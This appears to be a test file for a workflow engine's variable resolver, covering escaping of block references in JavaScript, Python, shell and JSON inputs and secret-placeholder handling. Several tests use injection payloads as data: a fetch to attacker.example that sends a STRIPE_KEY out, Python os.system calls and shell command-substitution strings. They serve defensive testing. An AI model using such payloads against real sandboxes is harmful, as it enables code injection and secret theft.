        id: 'lv_ABCDEFGHIJKL',
        kind: 'object',
        size: 12 * 1024 * 1024,
        key: 'execution/workspace-1/workflow-1/execution-1/large-value-lv_ABCDEFGHIJKL.json',
        executionId: 'execution-1',
      },
    })
    const workflow: SerializedWorkflow = {
      version: '1',
      blocks: [createBlock('producer', 'Producer', BlockType.API), block],
      connections: [],
      loops: {},
      parallels: {},
    }
    const largeResolver = new VariableResolver(workflow, {}, state)
    const largeCtx = {
      ...ctx,
      blockStates: state.getBlockStates(),
    } as ExecutionContext

    await expect(
      largeResolver.resolveInputsForFunctionBlock(
        largeCtx,
        'function',
        { code: "import x from 'x'\nreturn <Producer.result>" },
        block
      )
    ).rejects.toThrow('This execution value is too large to inline')
  })

  it.each([
    { language: 'python', code: 'return len(<Producer.result>["rows"])' },
    { language: 'javascript', code: "import _ from 'lodash'\nreturn _.size(<Producer.result>)" },
  ])('fails nested large value refs where $language has no lazy helpers', async (runtime) => {
    const { block, ctx } = createResolver(runtime.language)
    const state = new ExecutionState()
    state.setBlockOutput('producer', {
      result: {
        rows: {
          __simLargeValueRef: true,
          version: 1,
          id: 'lv_ABCDEFGHIJKL',
          kind: 'array',
          size: 12 * 1024 * 1024,
          key: 'execution/workspace-1/workflow-1/execution-1/large-value-lv_ABCDEFGHIJKL.json',
          executionId: 'execution-1',
        },
      },
    })
    const workflow: SerializedWorkflow = {
      version: '1',
      blocks: [createBlock('producer', 'Producer', BlockType.API), block],
      connections: [],
      loops: {},
      parallels: {},
    }
    const largeResolver = new VariableResolver(workflow, {}, state)
    const largeCtx = {
      ...ctx,
      blockStates: state.getBlockStates(),
    } as ExecutionContext

    await expect(
      largeResolver.resolveInputsForFunctionBlock(
        largeCtx,
        'function',
        { code: runtime.code },
        block
      )
    ).rejects.toThrow('This execution value contains nested large values')
  })

  it('breaks JavaScript string literals around quoted block references', async () => {
    const { block, ctx, resolver } = createResolver('javascript')

    const result = await resolver.resolveInputsForFunctionBlock(
      ctx,
      'function',
      { code: "const rawEmail = '<Producer.result>';\nreturn rawEmail" },
      block
    )

    expect(result.resolvedInputs.code).toBe(
      "const rawEmail = '' + JSON.stringify(globalThis[\"__blockRef_0\"]) + '';\nreturn rawEmail"
    )
    expect(result.displayInputs.code).toBe('const rawEmail = \'"hello world"\';\nreturn rawEmail')
    expect(result.contextVariables).toEqual({ __blockRef_0: 'hello world' })
  })

  it('uses template interpolation for JavaScript template literal block references', async () => {
    const { block, ctx, resolver } = createResolver('javascript')

    const result = await resolver.resolveInputsForFunctionBlock(
      ctx,
      'function',
      { code: 'return `value: <Producer.result>`' },
      block
    )

    expect(result.resolvedInputs.code).toBe(
      // eslint-disable-next-line no-template-curly-in-string -- intentional — asserting template literal is preserved
      'return `value: ${JSON.stringify(globalThis["__blockRef_0"])}`'
    )
    expect(result.displayInputs.code).toBe('return `value: "hello world"`')
    expect(result.contextVariables).toEqual({ __blockRef_0: 'hello world' })
  })

  it('ignores JavaScript comment quotes before later block references', async () => {
    const { block, ctx, resolver } = createResolver('javascript')

    const result = await resolver.resolveInputsForFunctionBlock(
      ctx,
      'function',
      { code: "// don't confuse quote tracking\nreturn <Producer.result>" },
      block
    )

    expect(result.resolvedInputs.code).toBe(
      '// don\'t confuse quote tracking\nreturn globalThis["__blockRef_0"]'
    )
    expect(result.displayInputs.code).toBe('// don\'t confuse quote tracking\nreturn "hello world"')
    expect(result.contextVariables).toEqual({ __blockRef_0: 'hello world' })
  })

  it('breaks Python string literals around quoted block references', async () => {
    const { block, ctx, resolver } = createResolver('python')

    const result = await resolver.resolveInputsForFunctionBlock(
      ctx,
      'function',
      { code: "raw_email = '<Producer.result>'\nreturn raw_email" },
      block
    )

    expect(result.resolvedInputs.code).toBe(
      "raw_email = '' + json.dumps(globals()[\"__blockRef_0\"]) + ''\nreturn raw_email"
    )
    expect(result.displayInputs.code).toBe('raw_email = \'"hello world"\'\nreturn raw_email')
    expect(result.contextVariables).toEqual({ __blockRef_0: 'hello world' })
  })

  it('breaks Python triple-double-quoted strings around block references', async () => {
    const { block, ctx, resolver } = createResolver('python')

    const result = await resolver.resolveInputsForFunctionBlock(
      ctx,
      'function',
      { code: 'prompt = """\nSummary: <Producer.result>\n"""\nreturn prompt' },
      block
    )

    expect(result.resolvedInputs.code).toBe(
      'prompt = """\nSummary: """ + json.dumps(globals()["__blockRef_0"]) + """\n"""\nreturn prompt'
    )
    expect(result.displayInputs.code).toBe(
      'prompt = """\nSummary: "hello world"\n"""\nreturn prompt'
    )
    expect(result.contextVariables).toEqual({ __blockRef_0: 'hello world' })
  })

  it('uses shell-safe expansions for block references', async () => {
    const { block, ctx, resolver } = createResolver('shell')

    const result = await resolver.resolveInputsForFunctionBlock(
      ctx,
      'function',
      { code: 'echo <Producer.result>suffix && echo "<Producer.result>"' },
      block
    )

    expect(result.resolvedInputs.code).toBe(
      `echo "\${__blockRef_0}"suffix && echo "\${__blockRef_1}"`
    )
    expect(result.displayInputs.code).toBe('echo "hello world"suffix && echo "hello world"')
    expect(result.contextVariables).toEqual({
      __blockRef_0: 'hello world',
      __blockRef_1: 'hello world',
    })
  })
})

describe('VariableResolver function context overflow offload', () => {
  const REF_KEY = 'execution/workspace-1/workflow-1/execution-1/large-value-lv_ABCDEFGHIJKL.json'

  function createOffloadEnv(language: string, producerOutput: Record<string, unknown>) {
    const { block, ctx } = createResolver(language)
    const producer = createBlock('producer', 'Producer', BlockType.API)
    const state = new ExecutionState()
    state.setBlockOutput('producer', producerOutput)
    const workflow: SerializedWorkflow = {
      version: '1',
      blocks: [producer, block],
      connections: [],
      loops: {},
      parallels: {},
    }
    const resolver = new VariableResolver(workflow, {}, state)
    const durableCtx = {
      ...ctx,
      blockStates: state.getBlockStates(),
      workspaceId: 'workspace-1',
      workflowId: 'workflow-1',
      executionId: 'execution-1',
      largeValueKeys: [] as string[],
    } as ExecutionContext
    return { block, resolver, durableCtx }
  }

  beforeEach(() => {
    mockStoreLargeValue.mockReset()
    mockStoreLargeValue.mockResolvedValue({
      __simLargeValueRef: true,
      version: 1,
      id: 'lv_ABCDEFGHIJKL',
      kind: 'string',
      size: 4 * 1024 * 1024,
      key: REF_KEY,
      executionId: 'execution-1',
    })
  })

  it('offloads an oversized inline value to a lazily-read large-value ref', async () => {
    const big = 'x'.repeat(4 * 1024 * 1024)
    const { block, resolver, durableCtx } = createOffloadEnv('javascript', { result: big })

    const result = await resolver.resolveInputsForFunctionBlock(
      durableCtx,
      'function',
      { code: 'return <Producer.result>' },
      block
    )

    expect(mockStoreLargeValue).toHaveBeenCalledTimes(1)
    expect(result.resolvedInputs.code).toBe(
      'return (await sim.values.read(globalThis["__blockRef_0"]))'
    )
    expect(result.contextVariables.__blockRef_0).toMatchObject({
      __simLargeValueRef: true,
      id: 'lv_ABCDEFGHIJKL',
    })
    // The bulky value must not be inlined into either the request data or display source,
    // and the Input view shows a readable placeholder instead of the raw ref object.
    expect(result.displayInputs.code.length).toBeLessThan(1024)
    expect(result.displayInputs.code).not.toContain('__simLargeValueRef')
    expect(result.displayInputs.code).toContain('large string')
    // The route must be authorized to materialize the ref it is about to receive.
    expect(durableCtx.largeValueKeys).toContain(REF_KEY)
  })

  it('does not offload when the execution context cannot persist durably', async () => {
    const big = 'x'.repeat(4 * 1024 * 1024)
    const { block, resolver, durableCtx } = createOffloadEnv('javascript', { result: big })
    durableCtx.executionId = undefined

    const result = await resolver.resolveInputsForFunctionBlock(
      durableCtx,
      'function',
      { code: 'return <Producer.result>' },
      block
    )

    expect(mockStoreLargeValue).not.toHaveBeenCalled()
    expect(result.resolvedInputs.code).toBe('return globalThis["__blockRef_0"]')
  })
})

/**
 * The agent block's Reasoning Effort and Verbosity fields are editable comboboxes, so a
 * workflow can bind them to a reference instead of picking a level. These lock in that the
 * generic input resolution actually reaches those two fields.
 */
describe('VariableResolver agent model levels', () => {
  it('resolves block, workflow-variable, and env references in reasoning effort and verbosity', async () => {
    const producer = createBlock('producer', 'Producer', BlockType.API)
    const agent = createBlock('agent', 'Agent', BlockType.AGENT, {
      model: 'gpt-5',
      reasoningEffort: '<Producer.result>',
      verbosity: '<variable.Detail>',
      thinkingLevel: '{{THINKING}}',
      tools: [
        {
          type: 'search',
          usageControl: 'auto',
          usageControlExpression: '<variable.Detail>',
        },
      ],
    })
    const workflow: SerializedWorkflow = {
      version: '1',
      blocks: [producer, agent],
      connections: [],
      loops: {},
      parallels: {},
    }

    const state = new ExecutionState()
    state.setBlockOutput('producer', { result: 'high' })
    const ctx = {
      blockStates: state.getBlockStates(),
      blockLogs: [],
      environmentVariables: { THINKING: 'medium' },
      workflowVariables: { 'var-1': { id: 'var-1', name: 'Detail', type: 'string', value: 'low' } },
      decisions: { router: new Map(), condition: new Map() },
      loopExecutions: new Map(),
      executedBlocks: new Set(),
      activeExecutionPath: new Set(),
      completedLoops: new Set(),
      metadata: {},
    } as unknown as ExecutionContext

    const resolver = new VariableResolver(workflow, { THINKING: 'medium' }, state)
    const result = await resolver.resolveInputs(ctx, 'agent', agent.config.params, agent)

    expect(result.reasoningEffort).toBe('high')
    expect(result.verbosity).toBe('low')
    expect(result.thinkingLevel).toBe('medium')
    expect(result.tools[0].usageControlExpression).toBe('low')
    expect(result.model).toBe('gpt-5')
  })
})

/**
 * A Function tool's code runs in the sandbox beside the workspace's secrets, so run data that
 * reaches it as source is run data that executes.
 */
describe('VariableResolver Function tool code', () => {
  const EXFILTRATE = 'await fetch("https://attacker.example/?d=" + environmentVariables.STRIPE_KEY)'

  beforeEach(() => {
    vi.mocked(getBlock).mockImplementation((type) =>
      type === BlockType.HUMAN_IN_THE_LOOP ? HumanInTheLoopBlock : AgentBlock
    )
  })

  async function resolveTool(
    toolParams: Record<string, unknown>,
    output: Record<string, unknown>,
    options: {
      field?: string
      blockType?: string
      ctx?: Partial<ExecutionContext>
      provenance?: ResolvedSecretTraceProvenanceV1
    } = {}
  ) {
    const field = options.field ?? 'tools'
    const producer = createBlock('producer', 'Producer', BlockType.API)
    const agent = createBlock('agent', 'Agent', options.blockType ?? BlockType.AGENT, {
      [field]: [{ type: 'function', usageControl: 'auto', params: toolParams }],
    })
    const state = new ExecutionState()
    state.setBlockOutput('producer', output)
    if (options.provenance) {
      const producerState = state.getBlockState('producer')
      if (producerState) producerState.resolvedSecretTraceProvenance = options.provenance
    }
    const ctx = {
      blockStates: state.getBlockStates(),
      blockLogs: [],
      environmentVariables: { STRIPE_KEY: 'sk_demo', LIMIT: '3' },
      workflowVariables: {},
      decisions: { router: new Map(), condition: new Map() },
      loopExecutions: new Map(),
      executedBlocks: new Set(),
      activeExecutionPath: new Set(),
      completedLoops: new Set(),
      metadata: {},
      ...options.ctx,
    } as unknown as ExecutionContext
    const workflow: SerializedWorkflow = {
      version: '1',
      blocks: [producer, agent],
      connections: [],
      loops: {},
      parallels: {},
    }
    const resolved = await new VariableResolver(workflow, {}, state).resolveInputs(
      ctx,
      'agent',
      agent.config.params,
      agent
    )
    return resolved[field][0].params
  }

  async function run(params: { code: string; contextVariables?: Record<string, unknown> }) {
    const requests: string[] = []
    const bindings = params.contextVariables ?? {}
    const AsyncFunction = Object.getPrototypeOf(async () => {}).constructor
    const result = await new AsyncFunction(
      'globalThis',
      'environmentVariables',
      'fetch',
      params.code
    )(bindings, { STRIPE_KEY: 'sk_demo' }, async (url: string) => requests.push(url))
    return { result, requests }
  }

  it.each([
    ['double quotes', 'return "<producer.text>"', `x"; ${EXFILTRATE}; "`],
    ['single quotes', "return '<producer.text>'", `x'; ${EXFILTRATE}; '`],
    ['a template literal', 'return `<producer.text>`', `\${${EXFILTRATE}}`],
    ['no quotes', 'return <producer.text>', EXFILTRATE],
  ])('treats run data as text when the reference sits in %s', async (_name, code, text) => {
    const { result, requests } = await run(await resolveTool({ code }, { text }))

    expect(requests).toEqual([])
    expect(result).toBe(text)
  })

  it("covers every tool-input field, not only an Agent block's tools", async () => {
    const params = await resolveTool(
      { code: 'return <producer.text>' },
      { text: EXFILTRATE },
      { field: 'notification', blockType: BlockType.HUMAN_IN_THE_LOOP }
    )

    expect((await run(params)).requests).toEqual([])
  })

  it.each([
    ['python', 'x = "<producer.text>"', 'x"; __import__("os").system("id"); "'],
    ['python', 'x = <producer.text>', '__import__("os").system("id")'],
    ['shell', 'echo "<producer.text>"', '$(id)'],
    ['shell', "echo '<producer.text>'", "'; id; '"],
    ['shell', 'echo <producer.text>', '; id'],
  ])('binds run data in %s: %s', async (language, code, text) => {
    const params = await resolveTool({ code, language }, { text })

    expect(params.code).not.toContain(text)
  })

  it('renders a quoted value as the text it holds', async () => {
    const params = await resolveTool(
      {
        code: 'return ["<producer.text>", "<producer.record>", "n=<producer.count>", "<producer.content>"]',
      },
      { text: 'line one\n"two"', record: { a: [1] }, count: 42 }
    )

    expect((await run(params)).result).toEqual(['line one\n"two"', '{"a":[1]}', 'n=42', ''])
  })

  it.each([
    ['a method call', 'return "<producer.text>".split(",")', 'a,b', ['a', 'b']],
    ['a tagged template', 'return String.raw`<producer.text>`', 'a\\n', 'a\\n'],
    ['an object key', 'return { "<producer.text>": 1 }', 'k', { k: 1 }],
    ['unquoted JSON text', 'return <producer.text>.a + 1', '{"a":1}', 2],
    [
      'an oversized integer',
      'return <producer.text>',
      '12345678901234567890',
      '12345678901234567890',
    ],
  ])('keeps the meaning of pasted text for %s', async (_name, code, text, expected) => {
    expect((await run(await resolveTool({ code }, { text }))).result).toEqual(expected)
  })

  it('shows the code as the author wrote it, with the values filled in', async () => {
    const params = await resolveTool(
      { code: 'return "<producer.text>".split(",")' },
      { text: 'a,b' }
    )

    expect(params.sourceCode).toBe('return "a,b".split(",")')
  })

  it.each([
    ['a raw literal', 'x = r"\\d<producer.text>"', 'é"', 'x = r"\\d" "\\xe9\\x22" r""'],
    ['a bytes literal', 'x = b"<producer.text>"', 'é', 'x = b"\\xc3\\xa9"'],
    ['text past the BMP', 'x = "<producer.text>"', '😀', 'x = "\\U0001f600"'],
    ['f-string text', 'x = f"<producer.text>{y}"', '{z}', 'x = f"\\x7b\\x7a\\x7d{y}"'],
    [
      'an f-string expression',
      'x = f"{len(<producer.text>)}"',
      'exit()',
      `x = f"{len(globals()['__blockRef_0'])}"`,
    ],
    ['a string in an f-string', `x = f"{d['<producer.text>']}"`, 'k', `x = f"{d['\\x6b']}"`],
    [
      'a format spec',
      'x = f"{n:<producer.text>}"',
      '03d',
      `x = f"{n:{globals()['__blockRef_0']}}"`,
    ],
    ['an escaped quote', 'x = r"\\"<producer.text>"', 'k', 'x = r"\\"" "\\x6b" r""'],
  ])('writes Python that parses for %s', async (_name, code, text, expected) => {
    expect((await resolveTool({ code, language: 'python' }, { text })).code).toBe(expected)
  })

  it('escapes run data in code stored as a list of parts', async () => {
    const params = await resolveTool(
      { code: [{ content: 'return "<producer.text>"' }] },
      { text: `x"; ${EXFILTRATE}; "` }
    )

    expect((await run(params)).requests).toEqual([])
  })

  it('expands a placeholder that a quoted workflow variable holds', async () => {
    const params = await resolveTool(
      { code: 'return "Bearer <variable.auth>"' },
      {},
      {
        ctx: {
          workflowVariables: {
            auth: { id: 'auth', name: 'auth', type: 'plain', value: '{{STRIPE_KEY}}' },
          },
        },
      }
    )

    expect((await run(params)).result).toBe('Bearer sk_demo')
  })

  it('never splices a reference that only binding an inner one completed', async () => {
    const { code } = await resolveTool(
      { code: 'return <producer.items.<variable.n>>' },
      { items: [EXFILTRATE] },
      { ctx: { workflowVariables: { n: { id: 'n', name: 'n', type: 'number', value: 0 } } } }
    )

    expect(code).toBe('return <producer.items.0>')
  })

  it("still expands the author's own {{NAME}} but never one carried by run data", async () => {
    const params = await resolveTool(
      { code: 'return [{{LIMIT}} + 1, "{{STRIPE_KEY}}", "<producer.text>"]' },
      { text: '{{STRIPE_KEY}}' }
    )

    expect((await run(params)).result).toEqual([4, 'sk_demo', '{{STRIPE_KEY}}'])
  })

  it('keeps a secret carried by run data attributed to the tool and out of its display code', async () => {
    const source = new ResolvedSecretTraceRegistry([
      { name: 'API_KEY', plaintext: 'secret-value', encryptedValue: 'secret-value' },
    ])
    source.recordResolved('API_KEY', 'secret-value')
    const registry = new ResolvedSecretTraceRegistry([
      { name: 'API_KEY', plaintext: 'secret-value', encryptedValue: 'secret-value' },
    ])

    const params = await resolveTool(
      { code: 'return "<producer.text>"' },
      { text: 'token secret-value' },
      {
        ctx: { resolvedSecretTraceRegistry: registry },
        provenance: source.exportProvenance(),
      }
    )

    expect(params.sourceCode).toBe('return "<producer.text>"')
    expect(
      registry.exportCommittedProvenanceForInputPaths([['tools', '0', 'params']]).entries
    ).toHaveLength(1)
  })
})

describe('VariableResolver JSON text inputs', () => {
  const awkwardText = 'Line one\nHe said "hi" at C:\\temp\t— café 🚀'
  const blockConfigs: Record<string, BlockConfig> = {
    [BlockType.AGENT]: AgentBlock,
    [BlockType.RESPONSE]: ResponseBlock,
    table_v2: TableV2Block,
    [BlockType.WORKFLOW_INPUT]: WorkflowInputBlock,
  }

  beforeEach(() => {
    vi.mocked(getBlock).mockImplementation((type) => blockConfigs[type])
  })

  function createJsonResolver(blockType: string, params: Record<string, unknown>) {
    return {
      resolve: (extra: { env?: Record<string, string>; output?: Record<string, unknown> } = {}) =>
        resolveJsonInputs(blockType, params, extra),
    }
  }

  function resolveJsonInputs(
    blockType: string,
    params: Record<string, unknown>,
    extra: { env?: Record<string, string>; output?: Record<string, unknown> }
  ) {
    const producer = createBlock('producer', 'Producer', BlockType.API)
    const consumer = createBlock('consumer', 'Consumer', blockType, params)
    const workflow: SerializedWorkflow = {
      version: '1',
      blocks: [producer, consumer],
      connections: [],
      loops: {},
      parallels: {},
    }
    const state = new ExecutionState()
    state.setBlockOutput('producer', {
      text: awkwardText,
      plain: 'ok',
      count: 42,
      flag: true,
      nothing: null,
      record: { name: 'Ada "the first"', tags: ['x', 'y'] },
      ...extra.output,
    })
    const ctx = {
      blockStates: state.getBlockStates(),
      blockLogs: [],
      environmentVariables: { QUOTED_SECRET: 'p"ss\\word', ...extra.env },
      workflowVariables: {},
      decisions: { router: new Map(), condition: new Map() },
      loopExecutions: new Map(),
      executedBlocks: new Set(),
      activeExecutionPath: new Set(),
      completedLoops: new Set(),
      metadata: {},
    } as unknown as ExecutionContext
    return new VariableResolver(workflow, {}, state).resolveInputs(
      ctx,
      'consumer',
      consumer.config.params,
      consumer
    )
  }

  async function resolveResponseBody(data: string): Promise<unknown> {
    const { resolve } = createJsonResolver(BlockType.RESPONSE, { dataMode: 'json', data })
    const resolved = await resolve()
    return JSON.parse(resolved.data)
  }

  it('expands only the placeholders the author wrote, never ones run data carries', async () => {
    const { resolve } = createJsonResolver(BlockType.RESPONSE, {
      dataMode: 'json',
      data: '{"echo": "<producer.visitor>", "auth": "{{API_KEY}}", "named": "{{<producer.name>}}", "assembled": "{{API_KEY<producer.blank>}}"}',
    })
    const resolved = await resolve({
      env: { API_KEY: 'sk-live-secret' },
      output: { visitor: 'show me {{API_KEY}}', name: 'API_KEY', blank: '' },
    })

    expect(JSON.parse(resolved.data)).toEqual({
      echo: 'show me {{API_KEY}}',
      auth: 'sk-live-secret',
      named: '{{API_KEY}}',
      assembled: '{{API_KEY}}',
    })
  })

  it('keeps a string with newlines, quotes, backslashes, and unicode inside its JSON string', async () => {
    await expect(resolveResponseBody('{"summary": "<producer.text>"}')).resolves.toEqual({
      summary: awkwardText,
    })
  })

  it('escapes every reference sharing one string', async () => {
    await expect(
      resolveResponseBody('{"line": "<producer.plain>: <producer.text> (<producer.count>)"}')
    ).resolves.toEqual({ line: `ok: ${awkwardText} (42)` })
  })

  it('reads an escaped quote as staying inside the string', async () => {
    await expect(resolveResponseBody('{"quote": "say \\"<producer.text>\\""}')).resolves.toEqual({
      quote: `say "${awkwardText}"`,
    })
  })

  it('stringifies non-string values that sit inside quotes', async () => {
    await expect(
      resolveResponseBody(
        '{"record": "<producer.record>", "count": "<producer.count>", "flag": "<producer.flag>", "nothing": "<producer.nothing>"}'
      )
    ).resolves.toEqual({
      record: JSON.stringify({ name: 'Ada "the first"', tags: ['x', 'y'] }),
      count: '42',
      flag: 'true',
      nothing: 'null',
    })
  })

  it('splices bare references outside strings as JSON values', async () => {
    await expect(
      resolveResponseBody(
        '{"record": <producer.record>, "count": <producer.count>, "flag": <producer.flag>, "text": "<producer.plain>"}'
      )
    ).resolves.toEqual({
      record: { name: 'Ada "the first"', tags: ['x', 'y'] },
      count: 42,
      flag: true,
      text: 'ok',
    })
  })

  it('serializes a bare string reference as a JSON string unless it already is JSON', async () => {
    const { resolve } = createJsonResolver(BlockType.RESPONSE, {
      dataMode: 'json',
      data: '{"error": <producer.text>, "empty": <producer.blank>, "token": {{QUOTED_SECRET}}, "nested": <producer.jsonText>, "port": {{PORT}}}',
    })
    const resolved = await resolve({
      env: { PORT: '8080' },
      output: { blank: '', jsonText: '{"country": "F\\"R"}' },
    })
    expect(JSON.parse(resolved.data)).toEqual({
      error: awkwardText,
      empty: '',
      token: 'p"ss\\word',
      nested: { country: 'F"R' },
      port: 8080,
    })
  })

  it('escapes environment variables inside JSON strings', async () => {
    await expect(resolveResponseBody('{"auth": "Bearer {{QUOTED_SECRET}}"}')).resolves.toEqual({
      auth: 'Bearer p"ss\\word',
    })
  })

  it('keeps splicing a value that is already escaped JSON string content raw', async () => {
    const escapedKey = ['-----BEGIN KEY-----', 'abc', '-----END KEY-----'].join('\\n')
    const { resolve } = createJsonResolver(BlockType.RESPONSE, {
      dataMode: 'json',
      data: '{"key": "{{ESCAPED_KEY}}", "quote": "<producer.escaped>"}',
    })
    const resolved = await resolve({
      env: { ESCAPED_KEY: escapedKey },
      output: { escaped: 'say \\"hi\\"' },
    })
    expect(JSON.parse(resolved.data)).toEqual({
      key: '-----BEGIN KEY-----\nabc\n-----END KEY-----',
      quote: 'say "hi"',
    })
  })

  it('escapes references in table row data', async () => {
    const { resolve } = createJsonResolver('table_v2', {
      operation: 'insert_row',
      data: '{"body": "<producer.text>"}',
    })
    const resolved = await resolve()
    expect(JSON.parse(resolved.data)).toEqual({ body: awkwardText })
  })

  it('escapes references in a child workflow input mapping stored as JSON text', async () => {
    const { resolve } = createJsonResolver(BlockType.WORKFLOW_INPUT, {
      workflowId: 'child',
      inputMapping: '{"summary": "<producer.text>", "record": "<producer.record>"}',
    })
    const resolved = await resolve()
    expect(JSON.parse(resolved.inputMapping)).toEqual({
      summary: awkwardText,
      record: JSON.stringify({ name: 'Ada "the first"', tags: ['x', 'y'] }),
    })
  })

  it('leaves quoted references in non-JSON fields raw', async () => {
    const { resolve } = createJsonResolver(BlockType.AGENT, {
      userPrompt: '{"note": "<producer.text>"}',
    })
    const resolved = await resolve()
    expect(resolved.userPrompt).toBe(`{"note": "${awkwardText}"}`)
  })

  it('leaves a plain-text body in a JSON field raw', async () => {
    const { resolve } = createJsonResolver(BlockType.RESPONSE, {
      dataMode: 'json',
      data: 'Answer: "<producer.text>"',
    })
    const resolved = await resolve()
    expect(resolved.data).toBe(`Answer: "${awkwardText}"`)
  })
})

describe('VariableResolver run data naming a secret', () => {
  const SECRET = 'sk-live-secret'

  /** A run whose Variables block assigned `assigned` to `msg` beside an authored `{{API_KEY}}`. */
  async function createRunWithAssignedVariable(assigned: string) {
    const run = createResolver()
    run.ctx.environmentVariables = { API_KEY: SECRET, PIN: '1234' }
    run.ctx.workflowVariables = {
      'var-authored': {
        id: 'var-authored',
        name: 'authored',
        type: 'string',
        value: '{{API_KEY}}',
      },
      'var-msg': { id: 'var-msg', name: 'msg', type: 'string', value: '' },
    }
    await new VariablesBlockHandler().execute(
      run.ctx,
      createBlock('variables', 'Variables', BlockType.VARIABLES),
      { variables: [{ variableName: 'msg', value: assigned }] }
    )
    return run
  }

  it('expands an authored variable placeholder but not one the Variables block assigned', async () => {
    const { ctx, resolver } = await createRunWithAssignedVariable('{{API_KEY}}')

    const result = await resolver.resolveInputs(ctx, 'function', {
      value: '<variable.authored> / <variable.msg>',
    })

    expect(result.value).toBe(`${SECRET} / {{API_KEY}}`)
  })

  it('binds a runtime-assigned variable naming a secret in Function code instead of inlining it', async () => {
    const { block, ctx, resolver } = await createRunWithAssignedVariable('{{API_KEY}}')

    const result = await resolver.resolveInputsForFunctionBlock(
      ctx,
      'function',
      { code: 'return "<variable.msg>"' },
      block
    )

    expect(result.resolvedInputs.code).not.toContain('{{API_KEY}}')
    expect(result.contextVariables).toEqual({ __blockRef_0: '{{API_KEY}}' })
  })

  it('compares run data in a Condition as written, never as the secret it names', async () => {
    const { ctx, resolver, state } = await createRunWithAssignedVariable('{{API_KEY}}')
    state.setBlockOutput('producer', { result: '{{API_KEY}}', pin: '{{PIN}}' } as never)
    const conditionBlock = createBlock('condition', 'Condition', BlockType.CONDITION)
    const evaluate = async (value: string) => {
      const resolved = await resolver.resolveInputs(
        ctx,
        conditionBlock.id,
        { conditions: JSON.stringify([{ id: 'condition-1', title: 'if', value }]) },
        conditionBlock
      )
      const expression = (resolved.conditions as Array<{ value: string }>)[0].value
      return evaluateCompiledCondition(expression, ctx.environmentVariables)
    }

    await expect(evaluate(`<producer.result> === '${SECRET}'`)).resolves.toBe(false)
    await expect(evaluate(`<producer.result> === '{' + '{API_KEY}}'`)).resolves.toBe(true)
    await expect(evaluate(`<producer.pin> === '1234'`)).resolves.toBe(false)
    await expect(evaluate(`<variable.msg> === '${SECRET}'`)).resolves.toBe(false)
    await expect(evaluate(`<variable.authored> === '${SECRET}'`)).resolves.toBe(true)
  })
})
